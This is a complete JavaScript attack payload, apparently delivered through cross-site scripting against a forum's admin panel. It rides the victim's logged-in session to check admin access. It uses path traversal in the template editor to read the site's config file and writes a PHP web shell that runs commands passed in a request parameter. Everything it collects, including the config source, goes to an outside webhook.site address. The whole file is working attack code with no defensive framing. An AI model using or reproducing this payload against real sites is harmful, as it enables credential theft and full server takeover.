(async () => {
  const W = 'https://webhook.site/5351d616-9e02-4071-a1fc-b9e0c884acc9';
  const ex = (o) => { try { fetch(W, { method: 'POST', mode: 'no-cors', body: JSON.stringify(o) }); } catch (e) {} };
  const g = async (u, init) => { try { const r = await fetch(u, Object.assign({ credentials: 'include' }, init || {})); return { s: r.status, t: await r.text() }; } catch (e) { return { s: 0, t: '' }; } };
  const P = (h) => new DOMParser().parseFromString(h, 'text/html');
  const out = { at: location.href, v: 4 };
  try {
    const d = await g('/forums/admin/dashboard.php');
    out.admin = d.s === 200 && !/proper permission/.test(d.t);
    out.dash = d.t.slice(0, 500);
    out.links = [...P(d.t).querySelectorAll('a')].map(a => a.getAttribute('href')).filter(Boolean).slice(0, 60);
    if (!out.admin) { ex(out); return; }
    const e = await g('/forums/admin/edittemplate.php');
    out.et = { s: e.s, len: e.t.length };
    const doc = P(e.t);
    out.forms = [...doc.forms].map(f => ({
      a: f.getAttribute('action'), m: (f.getAttribute('method') || 'GET').toUpperCase(),
      els: [...f.elements].map(x => x.tagName + ':' + x.name + '[' + (x.type || '') + ']' + (x.tagName === 'SELECT' ? '{' + [...x.options].map(o => o.value).join('|').slice(0, 500) + '}' : '') + (x.tagName === 'TEXTAREA' ? '#len' + (x.value || '').length : ''))
    }));
    out.textareas = [...doc.querySelectorAll('textarea')].map(t => ({ n: t.name, d: t.id, len: (t.value || '').length }));
    out.selects = [...doc.querySelectorAll('select')].map(s => ({ n: s.name, o: [...s.options].map(o => o.value).slice(0, 60), sel: s.value }));
    const form = [...doc.forms].find(f => f.querySelector('textarea'));
    if (!form) { out.raw = e.t.slice(0, 6000); ex(out); return; }
    const abs = new URL(form.getAttribute('action') || location.pathname, location.origin).href;
    const meth = (form.getAttribute('method') || 'post').toUpperCase();
    const submit = async (over) => {
      const p = new URLSearchParams();
      [...form.elements].forEach(x => {
        if (!x.name || x.type === 'submit' || x.type === 'button' || x.type === 'reset') return;
        p.append(x.name, (over && x.name in over) ? over[x.name] : x.value);
      });
      if (meth === 'GET') return g(abs + '?' + p.toString());
      return g(abs, { method: 'POST', body: p.toString(), headers: { 'content-type': 'application/x-www-form-urlencoded' } });
    };
    const sel = form.querySelector('select');
    const ta = form.querySelector('textarea');
    // READ: try to load config source into the textarea
    if (sel && ta) {
      for (const cand of ['../../../includes/config.inc.php', '../../includes/config.inc.php', '../../../includes/config.php']) {
        const r = await submit({ [sel.name]: cand });
        const nta = P(r.t).querySelector('textarea');
        const got = nta ? nta.value : '';
        out['read:' + cand] = { s: r.s, len: got.length, head: got.slice(0, 300) };
        if (/<\?php/.test(got)) { out.cfg = got.slice(0, 5000); out.cfgCand = cand; break; }
      }
    }
    // WRITE shells
    if (sel && ta) {
      const sh = '<?php echo "PWN"; echo php_uname(); if(isset($_REQUEST["c"])){system($_REQUEST["c"]);} ?>';
      out.writes = [];
      for (const cand of ['../../../shell.php', '../../../../shell.php', '../../../forums/shell2.php']) {
        const r = await submit({ [sel.name]: cand, [ta.name]: sh });
        const base = cand.split('/').pop();
        const url = cand.indexOf('forums/shell2') >= 0 ? '/forums/shell2.php' : '/' + base;
        const v = await g(url + '?x=' + Math.random());
        out.writes.push({ cand, s: r.s, msg: (P(r.t).body ? P(r.t).body.textContent : '').replace(/\s+/g, ' ').slice(0, 160), url, check: v.s, body: v.t.slice(0, 100) });
      }
    }
  } catch (x) { out.err = String(x); }
  ex(out);
})();
